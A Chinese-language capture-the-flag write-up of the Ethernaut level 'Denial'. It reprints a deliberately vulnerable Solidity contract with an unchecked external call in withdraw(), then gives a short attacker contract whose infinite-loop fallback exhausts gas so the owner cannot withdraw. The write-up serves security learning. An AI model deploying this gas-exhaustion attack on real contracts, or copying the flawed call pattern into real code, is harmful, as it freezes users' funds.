---
title: "Ethernaut 20 · Denial"
status: "published"
publishedAt: "2023-03-01T12:00:00+08:00"
summary: "外部调用怎样影响整个合约的可用性？"
category: "Ethernaut"
seriesOrder: 20
tags: ["Ethernaut", "合约安全", "拒绝服务", "外部调用"]
---

![文章封面](./images/photo-d64129aaa0cc.webp)

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
contract Denial {

    address public partner; // withdrawal partner - pay the gas, split the withdraw
    address public constant owner = address(0xA9E);
    uint timeLastWithdrawn;
    mapping(address => uint) withdrawPartnerBalances; // keep track of partners balances

    function setWithdrawPartner(address _partner) public {
        partner = _partner;
    }

    // withdraw 1% to recipient and 1% to owner
    function withdraw() public {
        uint amountToSend = address(this).balance / 100;
        // perform a call without checking return
        // The recipient can revert, the owner will still get their share
        partner.call{value:amountToSend}("");
        payable(owner).transfer(amountToSend);
        // keep track of last withdrawal time
        timeLastWithdrawn = block.timestamp;
        withdrawPartnerBalances[partner] +=  amountToSend;
    }

    // allow deposit of funds
    receive() external payable {}

    // convenience function
    function contractBalance() public view returns (uint) {
        return address(this).balance;
    }
}
```

通关条件： 在owner调用withdraw()时拒绝提取资金（合约仍有资金，并且交易的gas少于1M）。

这个题和king有点像，就是破环一个函数

可以直接破坏这个函数，我们可以让攻击合约先成为这个partner，然后调用这个withdraw（）函数，partner.call{value:amountToSend}("");它就会call调用我们的攻击函数，然后执行我们攻击函数中的fallback（）我们就再fallback（）中实现攻击,直接写一个死循环，消耗完所有的gas

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.6.0; //注意版本要换成这个，不然不支持死循环
contract hack{
    fallback() payable external{
        while(true){

        }
    }
}
```

但是这里有个问题，我直接在控制台调用了setWithdrawPartner()函数，按道理来说是不应该执行我攻击合约中的fallback（）方法的，但是确直接攻击成功了？

![Ethernaut 20 · Denial · 图 1](./images/figure-01.png)

![Ethernaut 20 · Denial · 图 2](./images/figure-02.png)
